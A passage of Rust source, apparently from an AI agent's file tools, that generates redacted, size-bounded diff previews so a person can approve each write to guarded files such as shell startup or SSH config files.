fn reference_end(value: &str, start: usize) -> Option<usize> {
    let rest = value.get(start..)?;
    if rest.starts_with("$(") {
        return find_dollar_paren_end(value, start);
    }
    if rest.starts_with("${") {
        return rest.find('}').map(|offset| start + offset + 1);
    }
    if rest.starts_with("$'") || rest.starts_with("$\"") {
        let quote = rest.chars().nth(1)?;
        return rest
            .get(2..)
            .and_then(|after| after.find(quote))
            .map(|offset| start + 2 + offset + quote.len_utf8());
    }
    let mut end = start + 1;
    while let Some(character) = value.get(end..).and_then(|rest| rest.chars().next()) {
        if character.is_ascii_alphanumeric() || character == '_' {
            end += character.len_utf8();
        } else {
            break;
        }
    }
    (end > start + 1).then_some(end)
}

fn mask_echo_literals(text: &str) -> String {
    let Some((prefix_end, is_printf)) = echo_prefix(text) else {
        return text.to_owned();
    };
    let mut output = text.get(..prefix_end).unwrap_or_default().to_owned();
    let mut remaining = text.get(prefix_end..).unwrap_or_default();
    let mut first_format = is_printf;
    while !remaining.is_empty() {
        let whitespace_len = remaining.len() - remaining.trim_start().len();
        output.push_str(remaining.get(..whitespace_len).unwrap_or_default());
        remaining = remaining.get(whitespace_len..).unwrap_or_default();
        if remaining.is_empty() {
            break;
        }
        if remaining.starts_with('|')
            || remaining.starts_with(';')
            || remaining.starts_with('&')
            || remaining.starts_with('>')
            || remaining.starts_with('<')
        {
            output.push_str(remaining);
            break;
        }
        let (token, tail) = split_shell_token(remaining);
        if token == "--" {
            output.push_str(token);
            remaining = tail;
            continue;
        }
        if first_format {
            first_format = false;
            let unquoted = strip_shell_quotes(token);
            let leftover = strip_format_specs(&unquoted);
            if leftover.chars().any(char::is_alphanumeric) {
                output.push_str(&mask_value_literals(token));
            } else {
                output.push_str(token);
            }
        } else if token.starts_with('-')
            && token
                .chars()
                .all(|character| character == '-' || character.is_ascii_alphabetic())
        {
            output.push_str(token);
        } else {
            output.push_str(&mask_value_literals(token));
        }
        remaining = tail;
    }
    output
}

fn echo_prefix(text: &str) -> Option<(usize, bool)> {
    let mut index = 0_usize;
    loop {
        let (word, tail) = next_plain_word(text, index)?;
        let trimmed = word.trim_matches(|character: char| character == '"' || character == '\'');
        let leaf = std::path::Path::new(trimmed)
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or(trimmed);
        if leaf == "echo" {
            return Some((tail, false));
        }
        if leaf == "printf" {
            return Some((tail, true));
        }
        if leaf == "command" {
            index = tail;
            if let Some((option, next)) = next_plain_word(text, index) {
                if option == "-p" {
                    index = next;
                } else if option.starts_with('-') {
                    return None;
                }
            }
            continue;
        }
        if leaf == "builtin" {
            index = tail;
            continue;
        }
        if leaf == "env" {
            index = tail;
            while let Some((option, next)) = next_plain_word(text, index) {
                if option.starts_with('-') || option.contains('=') {
                    index = next;
                } else {
                    break;
                }
            }
            continue;
        }
        return None;
    }
}

fn next_plain_word(text: &str, from: usize) -> Option<(&str, usize)> {
    let mut start = from;
    while text
        .get(start..)
        .and_then(|rest| rest.chars().next())
        .is_some_and(char::is_whitespace)
    {
        start += text
            .get(start..)
            .and_then(|rest| rest.chars().next())
            .map_or(0, char::len_utf8);
    }
    if start >= text.len() {
        return None;
    }
    let mut end = start;
    while let Some(character) = text.get(end..).and_then(|rest| rest.chars().next()) {
        if character.is_whitespace() {
            break;
        }
        end += character.len_utf8();
    }
    text.get(start..end).map(|word| (word, end))
}

fn escaped_end(text: &str, index: usize) -> usize {
    let after = index.saturating_add(1);
    let next = text
        .get(after..)
        .and_then(|rest| rest.chars().next())
        .map_or(0, char::len_utf8);
    after.saturating_add(next)
}

fn split_shell_token(text: &str) -> (&str, &str) {
    let mut index = 0_usize;
    let mut quote: Option<char> = None;
    while let Some(character) = text.get(index..).and_then(|rest| rest.chars().next()) {
        if character == '\\' {
            index = escaped_end(text, index);
            continue;
        }
        match quote {
            Some(open) => {
                if character == open {
                    quote = None;
                }
            }
            None => {
                if matches!(character, '"' | '\'') {
                    quote = Some(character);
                } else if character.is_whitespace()
                    || matches!(character, '|' | ';' | '&' | '>' | '<')
                {
                    break;
                }
            }
        }
        index += character.len_utf8();
    }
    text.split_at(index)
}

fn strip_shell_quotes(word: &str) -> String {
    word.trim_matches(|character: char| character == '"' || character == '\'')
        .to_owned()
}

fn strip_format_specs(word: &str) -> String {
    let mut output = String::with_capacity(word.len());
    let mut characters = word.chars().peekable();
    while let Some(character) = characters.next() {
        if character == '%' {
            for next in characters.by_ref() {
                if next.is_ascii_alphabetic() || next == '%' {
                    break;
                }
            }
        } else if character == '\\' {
            characters.next();
        } else {
            output.push(character);
        }
    }
    output
}

/// Mask the secrets of a diff, one run of equally marked lines at a time.
///
/// `-password=...` is not a line that starts with a key, so the markers are
/// removed before the redactor reads a run and put back on every line after.
fn redact_diff_text(diff: &str, secrets: Option<&SecretScope>) -> String {
    let mut redacted: Vec<String> = Vec::new();
    let mut marker = "";
    let mut run: Vec<&str> = Vec::new();
    for line in diff.split('\n') {
        let next = diff_marker(line);
        if next != marker && !run.is_empty() {
            redact_diff_run(&mut redacted, marker, &run, secrets);
            run.clear();
        }
        marker = next;
        run.push(line);
    }
    if !run.is_empty() {
        redact_diff_run(&mut redacted, marker, &run, secrets);
    }
    redacted.join("\n")
}

/// The diff marker a line carries: `+`, `-`, a space, or none.
fn diff_marker(line: &str) -> &str {
    match line.as_bytes().first() {
        Some(b'+') => "+",
        Some(b'-') => "-",
        Some(b' ') => " ",
        _ => "",
    }
}

/// Redact one run of lines that share `marker`, then restore the marker.
fn redact_diff_run(
    redacted: &mut Vec<String>,
    marker: &str,
    run: &[&str],
    secrets: Option<&SecretScope>,
) {
    let text = run
        .iter()
        .map(|line| line.get(marker.len()..).unwrap_or(""))
        .collect::<Vec<_>>()
        .join("\n");
    redacted.extend(
        redact_plain_text(&text, secrets)
            .split('\n')
            .map(|line| format!("{marker}{line}")),
    );
}

/// One step of an edit script over the current and the proposed lines.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Edit {
    /// A line both texts share, at this index of the current text.
    Keep(usize),
    /// A line only the current text has, at this index of the current text.
    Remove(usize),
    /// A line only the proposed text has, at this index of the proposed text.
    Add(usize),
}

/// Which of the three edit kinds a run of lines consists of.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Run {
    Keep,
    Remove,
    Add,
}

impl Run {
    /// The edit one line of this run produces at `index`.
    const fn at(self, index: usize) -> Edit {
        match self {
            Self::Keep => Edit::Keep(index),
            Self::Remove => Edit::Remove(index),
            Self::Add => Edit::Add(index),
        }
    }
}

/// One unit of work while building an edit script in order.
#[derive(Debug, Clone, Copy)]
enum Task {
    /// Diff `a[a_lo..a_hi]` against `b[b_lo..b_hi]`.
    Region {
        /// First current line of the region.
        a_lo: usize,
        /// One past the last current line of the region.
        a_hi: usize,
        /// First proposed line of the region.
        b_lo: usize,
        /// One past the last proposed line of the region.
        b_hi: usize,
    },
    /// Append `count` lines of `kind` starting at `index`.
    Emit {
        /// Which lines the run holds.
        kind: Run,
        /// Index of its first line in the list it belongs to.
        index: usize,
        /// How many lines it holds.
        count: usize,
    },
}

/// Split text into lines without their endings.
///
/// A final line lacking a newline cannot run into the next diff line, and a
/// carriage return is dropped from every line so a CRLF file reads like an
/// LF one.
fn split_lines(text: &str) -> Vec<&str> {
    if text.is_empty() {
        return Vec::new();
    }
    let mut lines: Vec<&str> = text
        .split('\n')
        .map(|line| line.strip_suffix('\r').unwrap_or(line))
        .collect();
    if lines.last().is_some_and(|line| line.is_empty()) {
        lines.pop();
    }
    lines
}

/// How many leading lines both lists share.
fn common_prefix_len(a: &[&str], b: &[&str]) -> usize {
    (0..a.len().min(b.len()))
        .take_while(|&index| a[index] == b[index])
        .count()
}

/// How many trailing lines both lists share.
fn common_suffix_len(a: &[&str], b: &[&str]) -> usize {
    (0..a.len().min(b.len()))
        .take_while(|&offset| a[a.len() - 1 - offset] == b[b.len() - 1 - offset])
        .count()
}

/// The meeting point of a shortest edit path through `current` and `proposed`,
/// which must differ in both their first and their last line.
///
/// Forward and reverse paths are grown one edit at a time until they meet on
/// a diagonal (Myers' algorithm, linear space); the point where they meet
/// divides the region into two smaller ones with a known edit distance. A
/// point of the grid is `column` lines into `current` and `row` lines into
/// `proposed`.
fn middle_snake(current: &[&str], proposed: &[&str]) -> Option<(usize, usize)> {
    let current_length = current.len();
    let proposed_length = proposed.len();
    let max_d = (current_length + proposed_length).div_ceil(2);
    // Diagonal `k` is stored at index `k + offset`. The offset also covers
    // the longer side, so the diagonal offset of `delta`
    // (`current_length - proposed_length`, of either sign) is itself a
    // non-negative index.
    let offset = max_d + 1 + current_length.max(proposed_length);
    let delta_index = offset + current_length - proposed_length;
    let odd = (current_length + proposed_length) % 2 == 1;
    let mut forward = vec![0_usize; offset + max_d + 2];
    let mut reverse = vec![0_usize; offset + max_d + 2];
    for d in 0..=max_d {
        // Diagonal `d - 2 * i` runs from `d` down to `-d`.
        for i in 0..=d {
            let diagonal = offset + d - 2 * i;
            let mut column = if i == d || (i != 0 && forward[diagonal - 1] < forward[diagonal + 1])
            {
                forward[diagonal + 1]
            } else {
                forward[diagonal - 1] + 1
            };
            if let Some(mut row) = (column + offset).checked_sub(diagonal) {
                while column < current_length
                    && row < proposed_length
                    && current[column] == proposed[row]
                {
                    column += 1;
                    row += 1;
                }
            }
            forward[diagonal] = column;
            // The reverse diagonal that meets this one is `delta - k`.
            if odd && d > 0 && delta_index.abs_diff(diagonal) < d {
                let mirrored = delta_index + offset - diagonal;
                if column + reverse[mirrored] >= current_length {
                    let row = (column + offset).checked_sub(diagonal)?;
                    return Some((column, row));
                }
            }
        }
        for i in 0..=d {
            let diagonal = offset + d - 2 * i;
            let mut column = if i == d || (i != 0 && reverse[diagonal - 1] < reverse[diagonal + 1])
            {
                reverse[diagonal + 1]
            } else {
                reverse[diagonal - 1] + 1
            };
            if let Some(mut row) = (column + offset).checked_sub(diagonal) {
                while column < current_length
                    && row < proposed_length
                    && current[current_length - 1 - column] == proposed[proposed_length - 1 - row]
                {
                    column += 1;
                    row += 1;
                }
            }
            reverse[diagonal] = column;
            if !odd && delta_index.abs_diff(diagonal) <= d {
                let mirrored = delta_index + offset - diagonal;
                if column + forward[mirrored] >= current_length {
                    let row = (column + offset).checked_sub(diagonal)?;
                    return Some((current_length - column, proposed_length - row));
                }
            }
        }
    }
    None
}

/// The edit script that turns `a` into `b`, in order.
fn edit_script(a: &[&str], b: &[&str]) -> Vec<Edit> {
    let mut edits = Vec::new();
    let mut stack = vec![Task::Region {
        a_lo: 0,
        a_hi: a.len(),
        b_lo: 0,
        b_hi: b.len(),
    }];
    while let Some(task) = stack.pop() {
        let Task::Region {
            a_lo,
            a_hi,
            b_lo,
            b_hi,
        } = task
        else {
            let Task::Emit { kind, index, count } = task else {
                continue;
            };
            edits.extend((0..count).map(|offset| kind.at(index + offset)));
            continue;
        };
        let region_a = &a[a_lo..a_hi];
        let region_b = &b[b_lo..b_hi];
        let prefix = common_prefix_len(region_a, region_b);
        let tail = common_suffix_len(&region_a[prefix..], &region_b[prefix..]);
        let a_mid = a_hi - tail;
        let b_mid = b_hi - tail;
        // LIFO: what is emitted last is pushed first.
        stack.push(Task::Emit {
            kind: Run::Keep,
            index: a_mid,
            count: tail,
        });
        let a_len = a_mid - a_lo - prefix;
        let b_len = b_mid - b_lo - prefix;
        if a_len == 0 && b_len == 0 {
            // Only the shared lines remain.
        } else if a_len == 0 {
            stack.push(Task::Emit {
                kind: Run::Add,
                index: b_lo + prefix,
                count: b_len,
            });
        } else if b_len == 0 {
            stack.push(Task::Emit {
                kind: Run::Remove,
                index: a_lo + prefix,
                count: a_len,
            });
        } else {
            let middle_a = &region_a[prefix..prefix + a_len];
            let middle_b = &region_b[prefix..prefix + b_len];
            let split = middle_snake(middle_a, middle_b)
                .filter(|&(x, y)| (x, y) != (0, 0) && (x, y) != (a_len, b_len));
            if let Some((x, y)) = split {
                stack.push(Task::Region {
                    a_lo: a_lo + prefix + x,
                    a_hi: a_mid,
                    b_lo: b_lo + prefix + y,
                    b_hi: b_mid,
                });
                stack.push(Task::Region {
                    a_lo: a_lo + prefix,
                    a_hi: a_lo + prefix + x,
                    b_lo: b_lo + prefix,
                    b_hi: b_lo + prefix + y,
                });
            } else {
                // No meeting point: remove the first line and go on, so
                // every region gets strictly smaller.
                stack.push(Task::Region {
                    a_lo: a_lo + prefix + 1,
                    a_hi: a_mid,
                    b_lo: b_lo + prefix,
                    b_hi: b_mid,
                });
                stack.push(Task::Emit {
                    kind: Run::Remove,
                    index: a_lo + prefix,
                    count: 1,
                });
            }
        }
        stack.push(Task::Emit {
            kind: Run::Keep,
            index: a_lo,
            count: prefix,
        });
    }
    edits
}

/// One range of a unified diff hunk header: `start,count`, the count alone
/// left out for a single line and the start kept as it is for none.
fn format_range(begin: usize, end: usize) -> String {
    let length = end - begin;
    if length == 1 {
        (begin + 1).to_string()
    } else if length == 0 {
        begin.to_string()
    } else {
        format!("{},{}", begin + 1, length)
    }
}

/// Unified diff of `a` against `b` without its file header.
///
/// `context` unchanged lines are drawn around each change, two changes closer
/// than that share one hunk, and every line number counts from `start` lines
/// above the window, where the unchanged head of the file was cut away.
fn unified_diff(
    a: &[&str],
    b: &[&str],
    edits: &[Edit],
    context: usize,
    start: usize,
) -> Vec<String> {
    let mut a_at = Vec::with_capacity(edits.len() + 1);
    let mut b_at = Vec::with_capacity(edits.len() + 1);
    let mut seen_a = 0_usize;
    let mut seen_b = 0_usize;
    a_at.push(seen_a);
    b_at.push(seen_b);
    for edit in edits {
        match edit {
            Edit::Keep(_) => {
                seen_a += 1;
                seen_b += 1;
            }
            Edit::Remove(_) => seen_a += 1,
            Edit::Add(_) => seen_b += 1,
        }
        a_at.push(seen_a);
        b_at.push(seen_b);
    }
    let mut lines = Vec::new();
    let mut pending: Vec<Edit> = Vec::new();
    let mut index = 0_usize;
    while let Some(first) = edits[index..]
        .iter()
        .position(|edit| !matches!(edit, Edit::Keep(_)))
    {
        let first = index + first;
        // The last change of the hunk: later changes closer than twice the
        // context belong to the same hunk. A context wider than the file
        // saturates instead of wrapping around to a small or negative gap.
        let mut last = first + 1;
        for (position, edit) in edits.iter().enumerate().skip(first + 1) {
            if position - last > context.saturating_mul(2) {
                break;
            }
            if !matches!(edit, Edit::Keep(_)) {
                last = position + 1;
            }
        }
        let hunk_start = first.saturating_sub(context);
        let hunk_end = last.saturating_add(context).min(edits.len());
        lines.push(format!(
            "@@ -{} +{} @@",
            format_range(a_at[hunk_start] + start, a_at[hunk_end] + start),
            format_range(b_at[hunk_start] + start, b_at[hunk_end] + start)
        ));
        for edit in &edits[hunk_start..hunk_end] {
            match *edit {
                Edit::Keep(line) => {
                    flush_change(&mut pending, &mut lines, a, b);
                    lines.push(format!(" {}", a[line]));
                }
                change => pending.push(change),
            }
        }
        flush_change(&mut pending, &mut lines, a, b);
        index = hunk_end;
    }
    lines
}

/// Draw a run of changes: its removed lines first, then its added ones, as a
/// reader expects a replacement to be shown whatever order the edit path
/// found them in.
fn flush_change(pending: &mut Vec<Edit>, lines: &mut Vec<String>, a: &[&str], b: &[&str]) {
    for edit in pending.iter().copied() {
        if let Edit::Remove(line) = edit {
            lines.push(format!("-{}", a[line]));
        }
    }
    for edit in pending.iter().copied() {
        if let Edit::Add(line) = edit {
            lines.push(format!("+{}", b[line]));
        }
    }
    pending.clear();
}

/// Unified diff of `old` against `new` without its file header.
///
/// Only the region between the first and the last change is compared, so a
/// small edit in a very large file is still a diff: the size bound applies to
/// the change, not to the file. `None` when even that region is too large to
/// diff while a person waits for the prompt. An empty result means the lines
/// are equal.
pub fn diff_lines(old: &str, new: &str, context: usize) -> Option<Vec<String>> {
    let a = split_lines(old);
    let b = split_lines(new);
    let same = common_prefix_len(&a, &b);
    let tail = common_suffix_len(&a[same..], &b[same..]);
    let start = same.saturating_sub(context);
    let cut_tail = tail.saturating_sub(context);
    let window_a = &a[start..a.len() - cut_tail];
    let window_b = &b[start..b.len() - cut_tail];
    let chars: usize = window_a
        .iter()
        .chain(window_b)
        .map(|line| line.chars().count())
        .sum();
    if chars > PROTECTED_DIFF_MAX_CHARS
        || window_a.len() + window_b.len() > PROTECTED_DIFF_MAX_LINES
    {
        return None;
    }
    let edits = edit_script(window_a, window_b);
    Some(unified_diff(window_a, window_b, &edits, context, start))
}

/// Group `value` with comma separators every three digits.
fn group_thousands(value: usize) -> String {
    let digits = value.to_string();
    let mut grouped = String::with_capacity(digits.len() + digits.len() / 3);
    for (position, digit) in digits.chars().enumerate() {
        if position > 0 && (digits.len() - position).is_multiple_of(3) {
            grouped.push(',');
        }
        grouped.push(digit);
    }
    grouped
}

/// `text`, or its two ends around `marker(hidden)`.
///
/// `hidden` is how many characters were left out. A long excerpt keeps its
/// head *and* its tail, so a payload cannot hide its end past the cut.
fn head_and_tail(text: &str, cap: usize, marker: impl FnOnce(usize) -> String) -> String {
    let total = text.chars().count();
    if total <= cap {
        return text.to_owned();
    }
    let half = cap / 2;
    let mut kept: String = text.chars().take(half).collect();
    kept.push_str(&marker(total - 2 * half));
    kept.extend(text.chars().skip(total - half));
    kept
}

/// A diff too long to send whole, with its middle left out.
///
/// The tail starts inside a line, so the first character of that line is
/// drawn in front of it: the line keeps its own `+`, `-`, or space marker and
/// can never pass for a line without one.
fn cut_file_diff(diff: &str) -> String {
    let characters: Vec<char> = diff.chars().collect();
    let half = FILE_DIFF_MAX_CHARS / 2;
    let tail_start = characters.len() - half;
    let line_start = characters[..tail_start]
        .iter()
        .rposition(|&character| character == '\n')
        .map_or(0, |position| position + 1);
    let mut cut: String = characters[..half].iter().collect();
    cut.push_str("\n \u{22ef}\n");
    cut.push(characters.get(line_start).copied().unwrap_or(' '));
    cut.push('\u{22ef}');
    cut.extend(characters[tail_start..].iter());
    cut
}

/// What a guarded write shows a person before they approve it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GuardedWritePreview {
    /// Prompt text: the operation and target, then a bounded excerpt of the change.
    pub text: String,
    /// The same change as a client draws it; `None` when there is no real
    /// diff to draw.
    pub file_diff: Option<ApprovalFileDiff>,
}

/// Inputs of one guarded-write preview.
#[derive(Debug, Clone)]
pub struct WritePreview<'a> {
    /// Operation named on the first line.
    pub op: Cow<'a, str>,
    /// Target named on the first line.
    pub path: Cow<'a, Path>,
    /// Full payload the tool will apply, sized and hashed when the excerpt is cut.
    pub payload: Cow<'a, str>,
    /// Current file text; `None` when it cannot be read, so the new content
    /// is shown instead of a diff.
    pub old: Option<Cow<'a, str>>,
    /// Proposed text diffed against `old`; `None` means `payload`.
    pub new: Option<Cow<'a, str>>,
    /// Text shown as it is instead of a diff.
    pub body: Option<Cow<'a, str>>,
    /// Unchanged lines shown around each change.
    pub context: usize,
    /// What the sized and hashed payload is called.
    pub payload_label: Cow<'a, str>,
}

impl Default for WritePreview<'_> {
    fn default() -> Self {
        Self {
            op: Cow::Borrowed(""),
            path: Cow::Borrowed(Path::new("")),
            payload: Cow::Borrowed(""),
            old: None,
            new: None,
            body: None,
            context: DIFF_CONTEXT_LINES,
            payload_label: Cow::Borrowed(DEFAULT_PAYLOAD_LABEL),
        }
    }
}

/// What the approval prompt shows for a guarded write.
///
/// The text names the operation and target, then shows a bounded excerpt of
/// the change. A cut excerpt is led by the size and the SHA-256 digest of the
/// full payload the tool will apply, because surfaces that shorten a long
/// prompt cut its end. Secrets are masked *before* the excerpt is cut: a value
/// sliced by the cut would otherwise lose the prefix or `KEY=` that
/// identifies it. Beside the text, `file_diff` carries the same change for a
/// client that draws diffs; it is `None` when there is no real diff to draw.
#[must_use]
pub fn protected_write_preview(
    preview: &WritePreview<'_>,
    secrets: Option<&SecretScope>,
) -> GuardedWritePreview {
    let mut drawable = false;
    let body = if let Some(body) = preview.body.as_deref() {
        body.to_owned()
    } else if let Some(old) = preview.old.as_deref() {
        let new = preview.new.as_deref().unwrap_or(preview.payload.as_ref());
        if old.contains(PRIVATE_KEY_MARKER) || new.contains(PRIVATE_KEY_MARKER) {
            // A diff can cut a key block from the markers it is masked by.
            format!("(the file holds a private key, hidden here: showing the new content)\n{new}")
        } else {
            match diff_lines(old, new, preview.context) {
                Some(diff) => {
                    drawable = true;
                    let joined = diff.join("\n");
                    if joined.is_empty() {
                        drawable = false;
                        if old == new {
                            "(no change)".to_owned()
                        } else {
                            "(only line endings change)".to_owned()
                        }
                    } else {
                        joined
                    }
                }
                None => format!(
                    "(current file too large to diff: showing the new content)\n{}",
                    preview.payload
                ),
            }
        }
    } else {
        preview.payload.clone().into_owned()
    };
    let redacted = if drawable {
        redact_diff_text(&body, secrets)
    } else {
        redact_plain_text(&body, secrets)
    };
    let body = redacted.trim_end_matches('\n').to_owned();
    let file_diff = drawable.then(|| {
        let partial = body.chars().count() > FILE_DIFF_MAX_CHARS;
        let diff = if partial {
            cut_file_diff(&body)
        } else {
            body.clone()
        };
        ApprovalFileDiff::new(
            &redact_display(&preview.path.display().to_string(), secrets),
            &diff,
            partial,
        )
    });
    let excerpt = head_and_tail(&body, PROTECTED_PREVIEW_MAX_CHARS, |hidden| {
        format!(
            "\n\u{26a0} partial preview: {} characters not shown, check the size and hash above\n",
            group_thousands(hidden)
        )
    });
    let mut text = sanitize_display_text(&format!("{} {}", preview.op, preview.path.display()))
        .replace('\n', " ");
    text.push('\n');
    if excerpt != body {
        let raw = preview.payload.as_bytes();
        let _ = writeln!(
            text,
            "{}: {} bytes, sha256 {}",
            preview.payload_label,
            raw.len(),
            Redactor::sha256_hex(raw)
        );
    }
    text.push_str(&excerpt);
    GuardedWritePreview {
        text: redact_display(&text, secrets),
        file_diff,
    }
}

/// Preview of a `write_file` to a guarded `target`.
///
/// `old` is the current text of the target, `None` when it could not be read
/// (the whole new content is shown instead) and empty when the file does not
/// exist yet.
#[must_use]
pub fn write_file_preview(
    target: &Path,
    content: &str,
    old: Option<String>,
    context_lines: usize,
    secrets: Option<&SecretScope>,
) -> GuardedWritePreview {
    let mut preview = WritePreview {
        path: Cow::Borrowed(target),
        payload: Cow::Borrowed(content),
        context: context_lines,
        ..WritePreview::default()
    };
    match old {
        None => {
            preview.op = Cow::Borrowed("write_file");
            preview.body = Some(Cow::Owned(format!(
                "(the current file could not be read)\n{content}"
            )));
        }
        Some(old) if old.is_empty() => {
            preview.op = Cow::Borrowed("write_file (new file)");
            preview.old = Some(Cow::Owned(old));
        }
        Some(old) => {
            preview.op = Cow::Borrowed("write_file");
            preview.old = Some(Cow::Owned(old));
        }
    }
    protected_write_preview(&preview, secrets)
}

/// Preview of a `patch_file` to a guarded `target`.
///
/// When the edit engine can apply the edit to the current text, the preview
/// is the diff of exactly what it writes, so a loose or repeated match shows
/// where it really lands; otherwise the two strings are all there is to show.
#[must_use]
pub fn patch_file_preview(
    target: &Path,
    old_text: &str,
    new_text: &str,
    replace_all: bool,
    current: Option<String>,
    context: usize,
    secrets: Option<&SecretScope>,
) -> GuardedWritePreview {
    let mut preview = WritePreview {
        op: Cow::Borrowed(if replace_all {
            "patch (replace all occurrences)"
        } else {
            "patch (replace)"
        }),
        path: Cow::Borrowed(target),
        payload: Cow::Borrowed(new_text),
        old: Some(Cow::Borrowed(old_text)),
        new: Some(Cow::Borrowed(new_text)),
        payload_label: Cow::Borrowed("replacement text"),
        context,
        ..WritePreview::default()
    };
    if let Some(current) = current
        && !current.is_empty()
        && let Some(edited) =
            applied_edit(&current, old_text, new_text, replace_all, target, secrets)
    {
        preview.old = Some(Cow::Owned(current));
        preview.new = Some(Cow::Owned(edited));
    }
    protected_write_preview(&preview, secrets)
}

/// The text the edit engine writes when it applies a patch, or `None` when it
/// would refuse the edit.
fn applied_edit(
    current: &str,
    old_text: &str,
    new_text: &str,
    replace_all: bool,
    target: &Path,
    secrets: Option<&SecretScope>,
) -> Option<String> {
    let (edited, found, _) = crate::fs_tools::patch_contents_with_secrets(
        target,
        current.as_bytes(),
        old_text,
        new_text,
        replace_all,
        secrets,
    )
    .ok()?;
    if found == 0 {
        return None;
    }
    String::from_utf8(edited).ok()
}

/// The Hermes home directories whose direct children are the agent's own
/// state rather than project-local configuration.
fn hermes_home_dirs(hermes_home: &HermesHome) -> Vec<PathBuf> {
    let root = hermes_home.root();
    let mut homes = vec![root.to_path_buf()];
    if let Some(base) = parent_hermes_base_root(root) {
        homes.push(base);
    }
    if let Some(configured) = environment_path("HERMES_HOME") {
        homes.push(configured);
    }
    if let Some(home) = home_environment_path() {
        homes.push(home.join(".hermes"));
    }
    homes
}

/// Unchanged lines shown around a change: none when either name of the
/// target is a shell startup or SSH config file.
fn context_for(target: &Path, requested: &Path, homes: &[PathBuf]) -> usize {
    if secret_neighbour_path(target, homes) || secret_neighbour_path(requested, homes) {
        0
    } else {
        DIFF_CONTEXT_LINES
    }
}

/// Whether an opened file has exactly one name, so the name the policy checked
/// is the only one its content can be reached under.
///
/// A second name could sit in a credentials location that a check of the
/// guarded name alone never sees.
fn has_single_link(metadata: &std::fs::Metadata) -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        metadata.nlink() == 1
    }
    #[cfg(not(unix))]
    {
        // Stable Windows code has no link count to read; the opened descriptor
        // is still verified to be a plain regular file.
        let _ = metadata;
        true
    }
}

/// The text of `target` before a write.
///
/// The file is opened through `policy` by the name it was requested under,
/// without following a link, and only what the opened descriptor proves is
/// read: a regular file with no other name, no longer than the preview's
/// byte cap.
///
/// `None` when the target is not text, is too large, has other names, or
/// cannot be read, and also when the file-safety policy refuses to read or
/// write it: a file the agent may not read (a guarded name linked to a
/// credentials file, for instance) has content no prompt may show. An empty
/// string means the file does not exist yet.
#[must_use]
pub fn current_text(
    requested: &Path,
    target: &Path,
    safety: &OutboundSafetyPolicy,
    policy: &PathPolicy,
) -> Option<String> {
    safety.check_read_path(target).ok()?;
    safety.check_write_path(target).ok()?;
    let (file, resolved) = match policy.open_read_resolved(requested) {
        Ok(opened) => opened,
        Err(HermesError::Io(error)) if error.kind() == std::io::ErrorKind::NotFound => {
            return Some(String::new());
        }
        Err(_) => return None,
    };
    safety.check_read_path(&resolved).ok()?;
    let metadata = file.metadata().ok()?;
    if !metadata.is_file() || !has_single_link(&metadata) {
        return None;
    }
    let cap = usize::try_from(MAX_CURRENT_TEXT_BYTES).ok()?;
    let mut bytes = Vec::new();
    file.take(MAX_CURRENT_TEXT_BYTES.saturating_add(1))
        .read_to_end(&mut bytes)
        .ok()?;
    if bytes.len() > cap {
        return None;
    }
    let text = String::from_utf8(bytes).ok()?;
    (!text.contains('\0')).then_some(text)
}

/// Whether prepared approval fields describe a guarded file write.
#[must_use]
pub fn is_file_write_approval(summary_fields: &serde_json::Map<String, Value>) -> bool {
    summary_fields.get("kind").and_then(Value::as_str) == Some(FILE_WRITE_APPROVAL_KIND)
}

/// Grant of a guarded file write: approval is asked for every single call, so
/// the grant only lets the approved call through.
struct GuardedWriteGrant;

impl ApprovalGrantHandle for GuardedWriteGrant {
    fn issue(&self) -> HermesResult<()> {
        Ok(())
    }
}

/// The prepared approval of one guarded write.
fn guarded_approval(
    guarded: GuardedWrite,
    target: &Path,
    preview: GuardedWritePreview,
) -> PreparedApproval {
    let mut summary_fields = serde_json::Map::new();
    summary_fields.insert("kind".to_owned(), json!(FILE_WRITE_APPROVAL_KIND));
    summary_fields.insert("pattern_key".to_owned(), json!(guarded.pattern_key()));
    summary_fields.insert(
        "description".to_owned(),
        json!(guarded.description(&target.display().to_string())),
    );
    summary_fields.insert("preview".to_owned(), json!(preview.text));
    if let Some(file_diff) = preview.file_diff {
        summary_fields.insert(
            "file_diff".to_owned(),
            json!({
                "path": file_diff.path,
                "diff": file_diff.diff,
                "partial": file_diff.partial,
            }),
        );
    }
    PreparedApproval {
        summary_fields,
        grant: Box::new(GuardedWriteGrant),
        routine_offer: false,
    }
}

/// A write the file tools will make to a guarded file.
struct GuardedTarget {
    /// Resolved path the write lands on.
    target: PathBuf,
    /// Guarded class of the write.
    guarded: GuardedWrite,
    /// Unchanged lines shown around a change.
    context: usize,
}

/// The guarded write a tool call would make.
///
/// The call is judged on its resolved target and on the name it was requested
/// under, so neither a link nor a guarded name escapes the gate. `None` when
/// the path is invalid (the tool reports that itself) or nothing is guarded.
fn guarded_target(requested_path: &str, ctx: &ToolContext) -> Option<GuardedTarget> {
    let requested = Path::new(requested_path);
    let anchored = anchor_requested_path(&ctx.workspace_root, requested).ok()?;
    let homes = hermes_home_dirs(&ctx.hermes_home);
    let target = ctx
        .path_policy
        .check_write(requested)
        .unwrap_or(anchored.clone());
    let guarded = classify_guarded_write(&target, &[], &homes)
        .or_else(|| classify_guarded_write(&anchored, &[], &homes))?;
    let context_lines = context_for(&target, &anchored, &homes);
    Some(GuardedTarget {
        target,
        guarded,
        context: context_lines,
    })
}

/// Prepare the approval of a `write_file` to a guarded file.
pub(crate) fn prepare_write_approval(
    requested_path: &str,
    content: &str,
    ctx: &ToolContext,
) -> HermesResult<Option<PreparedApproval>> {
    let Some(guarded) = guarded_target(requested_path, ctx) else {
        return Ok(None);
    };
    let safety =
        file_safety_policy_for(&ctx.workspace_root, &ctx.hermes_home).map_err(file_safety_error)?;
    let old = current_text(
        Path::new(requested_path),
        &guarded.target,
        &safety,
        &ctx.path_policy,
    );
    let preview = write_file_preview(
        &guarded.target,
        content,
        old,
        guarded.context,
        Some(ctx.secrets.as_ref()),
    );
    Ok(Some(guarded_approval(
        guarded.guarded,
        &guarded.target,
        preview,
    )))
}

/// Prepare the approval of a `patch_file` to a guarded file.
pub(crate) fn prepare_patch_approval(
    requested_path: &str,
    old_text: &str,
    new_text: &str,
    replace_all: bool,
    ctx: &ToolContext,
) -> HermesResult<Option<PreparedApproval>> {
    let Some(guarded) = guarded_target(requested_path, ctx) else {
        return Ok(None);
    };
    let safety =
